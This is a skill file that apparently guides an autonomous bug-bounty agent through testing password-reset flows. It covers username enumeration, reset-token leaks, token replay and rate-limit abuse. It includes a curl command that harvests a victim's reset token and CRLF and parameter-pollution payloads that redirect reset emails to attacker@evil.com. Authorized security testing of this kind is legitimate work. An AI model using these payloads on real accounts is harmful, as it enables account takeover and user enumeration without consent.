---
name: hunt-forgot-password
description: "Hunt Forgot Password / Account Recovery Authentication Flaws — 6 distinct patterns: (1) username enumeration via different responses for valid vs invalid email, (2) reset token exposed directly in the API response body, (3) reset token not invalidated after use (replay), (4) password reset link works from a different IP/browser (no binding), (5) no rate limit on the reset request endpoint, (6) reset email redirected to the attacker via email-parameter pollution / CC-header injection. These are the standalone recovery-flow broken-auth primitives — distinct from reset-email host-header poisoning (hunt-host-header) and the full ATO chain (hunt-ato owns password-reset as an ATO path; prove the primitive here, chain it there). Detection: trace the full forgot-password flow from request to token to use; check response diffs between valid/invalid emails; test token replay after consumption. Medium to High (enumeration=Medium, token-reuse=High, account-takeover=Critical when chained to known-email)."
sources: hackerone_public, public_research
report_count: 2
---

## Autonomous Testing Priority

**Start with username enumeration — it's the fastest win and gates the rest.**

**Pattern 1 — Username enumeration (response difference for valid vs invalid email):**
1. POST to the forgot-password endpoint with a clearly invalid email (e.g. `nonexistent@fakedomain12345.com`) — record the response body, status code, and length
2. POST with an email you know exists (or try common patterns like `admin@target.com`, `test@target.com`, `user@target.com`)
3. Compare responses: different message ("Email sent" vs "Email not found"), different HTTP status, or meaningfully different body length = username enumeration confirmed
4. Proof: enumeration is confirmed when the two responses differ measurably (baseline vs probe) in message text, status code, or body length

**Pattern 2 — Reset token exposed in the API response:**
Some APIs return the reset token directly in the response body (or a `Location`/redirect header) instead of only emailing it. POST to the forgot-password endpoint for a known victim email and grep the whole response:
```bash
curl -s -X POST https://target.com/api/forgot-password \
  -H 'Content-Type: application/json' -d '{"email":"victim@target.com"}' -D - \
| grep -iE 'token|reset|code|otp|[a-f0-9]{20,}'
```
If a token/link/OTP appears that lets you complete the reset, that is an immediate, anonymous, zero-interaction ATO. Disclosed class: Uber (reset token returned in the forgot-password HTTP response) and Grindr (anonymously issued token in the response body → full hijack by email alone).

**Pattern 3 — Reset token replay (reuse after use):**
1. Complete a full password reset cycle: request token → use it to reset password
2. Immediately try submitting the same token again to the reset-password endpoint
3. If the second submission returns 200 or "success" → token not invalidated after use

**Pattern 4 — No rate limit on reset requests:**
Submit the forgot-password endpoint 10-20 times rapidly with the same email. If all succeed without a 429, lockout, or CAPTCHA → no rate limit (enumeration + token flooding is possible).

**Pattern 5 — Redirect the reset email to the attacker (parameter pollution / CC injection):**
The reset link goes to the address the server *parses*, which may not be the one it validated. Try, against a victim email you control testing-side:
```
# JSON array / duplicate key (HPP) — second value or merged value wins on some stacks
{"email":["victim@target.com","attacker@evil.com"]}
{"email":"victim@target.com","email":"attacker@evil.com"}
# form HPP
email=victim@target.com&email=attacker@evil.com
# CC / BCC header injection via CRLF in the local part
email=victim@target.com%0d%0acc:attacker@evil.com
email=victim@target.com%0a%0dbcc:attacker@evil.com
# separator smuggling
email=victim@target.com,attacker@evil.com
email=victim@target.com%20attacker@evil.com
```
Oracle: the reset link (or a copy of it) arrives in the attacker inbox → zero-interaction ATO of the victim. Parsing differs by stack (PHP/Apache takes the last occurrence, Tomcat the first, IIS concatenates), so test every form. Host/`X-Forwarded-Host` variants of this (poisoning the link's *domain* rather than its recipient) belong to `hunt-host-header`.

**Content-type:** Forgot-password endpoints are often JSON-based REST APIs. Use `application/x-www-form-urlencoded` only if the endpoint is a traditional HTML form (check the login page's HTML to determine form encoding).

**Proof:** Username enumeration = measurably different response (body/status/length). Token exposure = token in response body. Token replay = second successful use of a consumed token.

---

## Vulnerability Classes in This Skill

### 1. Username Enumeration via Password Reset
Different error messages for valid vs invalid accounts leaks the user list without authentication. Even timing differences (fast "no user found" vs slow "email queued") count.

High-value targets: admin accounts, employee email patterns, API keys derived from usernames.

### 2. Weak / Predictable Reset Tokens
A reset token derived from timestamp, username, or sequential IDs can be brute-forced:
- `base64(email + timestamp)` — decodable
- 4-6 digit numeric code — 10K guesses, easily feasible with no rate limit
- Sequential `token=1234`, `token=1235` — trivially enumerable

### 3. Token Not Bound to Session or IP
Most apps generate a token, email it, and accept it from any browser. A truly bound token should only work from the same IP or require the original session cookie. If neither is enforced → link forwarding = account takeover.

**Token leak via `Referer` / third-party resources.** When the token rides in the reset-page URL (`/reset?token=…`) and that page loads any cross-origin resource (analytics, ads, fonts, a CDN image), the full URL — token included — leaks to that third party in the `Referer` header. Check the reset page's outbound requests: if the token appears in any cross-origin `Referer`, it's harvestable without the victim's inbox. Same leak via a `<meta name=referrer>` misconfig or an outbound link the victim clicks from the reset page. Disclosed token-leak→ATO class: <https://hackerone.com/reports/173551>.

### 4. Reset Link Doesn't Expire
Common best practice: reset tokens expire within ~15–60 minutes (no hard RFC mandates the exact value; OWASP recommends a short, single-use lifetime). If a token from 24 hours ago still works → persistence risk for phishing attacks.

### 5. No Rate Limit on Reset Endpoint
An uncapped reset endpoint enables:
- Email flooding (DoS against victim's inbox)
- Token brute-force if the token space is small
- Username enumeration at scale

### 6. Reset Email Redirected to Attacker (email-parameter pollution / CC injection)
The recipient is taken from the value the backend *parses*, not the one it displayed/validated — see Autonomous Pattern 5 for payloads. HPP (array or duplicate `email`), separator smuggling (`,` / space / `|`), and CRLF-injected `cc:`/`bcc:` headers all route a copy of the reset link to an attacker-controlled inbox → zero-interaction ATO of a victim whose email you know. Domain-level poisoning of the link (`Host` / `X-Forwarded-Host`) is the sibling vector owned by `hunt-host-header`.

---

## Related Skills

- **`hunt-ato`** — owns the account-takeover CHAIN (password-reset is its path #1). This skill finds/proves the recovery-flow primitive; hand off to hunt-ato to assemble the full takeover.
- **`hunt-host-header`** — owns reset-link poisoning via `Host` / `X-Forwarded-Host` (the domain-level sibling of Pattern 6). Reset flow, different injection point.
- **`hunt-cache-poison`** — only when the poisoned reset response is *cached and served to other users* (edge/CDN); plain reset-email poisoning is hunt-host-header, not here.
- **`hunt-brute-force`** — rate-limit testing depth (lockout vs throttle vs shadow-throttle) for Patterns 4-5 and small-token-space brute (Class 2)
- **`hunt-auth-bypass`** — if the reset flow can be skipped entirely (go to `/reset-password?token=` with empty/null token)
- **`hunt-mfa-bypass`** — if MFA is required after reset, test the bypass there

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques and recent research. Fetch the URL when a technique looks directly applicable to a target.

### Ransacking Your Password Reset Tokens (2023)
- **What:** Exfiltrate password reset tokens from Rails apps using Ransack search DSL injection
- **When to use:** Rails apps using Ransack gem for search/filter — especially admin panels
- **Key insight:** Ransack exposes ActiveRecord query DSL via GET params (`q[reset_password_token_start]=a`) — enumerate tokens character by character via boolean responses; works on any Ransack-exposed model attribute
- URL: https://positive.security/blog/ransack-data-exfiltration

### Forgot Password? Taking Over Accounts Kaminsky Style (2021)
- **What:** DNS-based password reset interception using Kaminsky-style DNS cache poisoning
- **When to use:** targets sending password reset emails where the MX lookup can be poisoned
- **Key insight:** poison the DNS cache for the victim's email domain MX record → reset emails route to attacker's mail server → token captured without any user interaction; practical when target's DNS resolver has low TTL or weak entropy
- URL: https://sec-consult.com/blog/detail/forgot-password-taking-over-user-accounts-kaminsky-style/

### The Password Reset MitM Attack (2017, IEEE S&P)
- **What:** Man-in-the-middle attack on password reset flows by exploiting HTTP-to-HTTPS downgrade in reset links
- **When to use:** targets where the password reset email contains an HTTP link or the reset page allows downgrade
- **Key insight:** many apps send reset links over HTTP or the reset page loads resources over HTTP → network attacker intercepts the token in transit; also applies when the reset endpoint doesn't enforce HSTS
- URL: https://www.ieee-security.org/TC/SP2017/papers/207.pdf
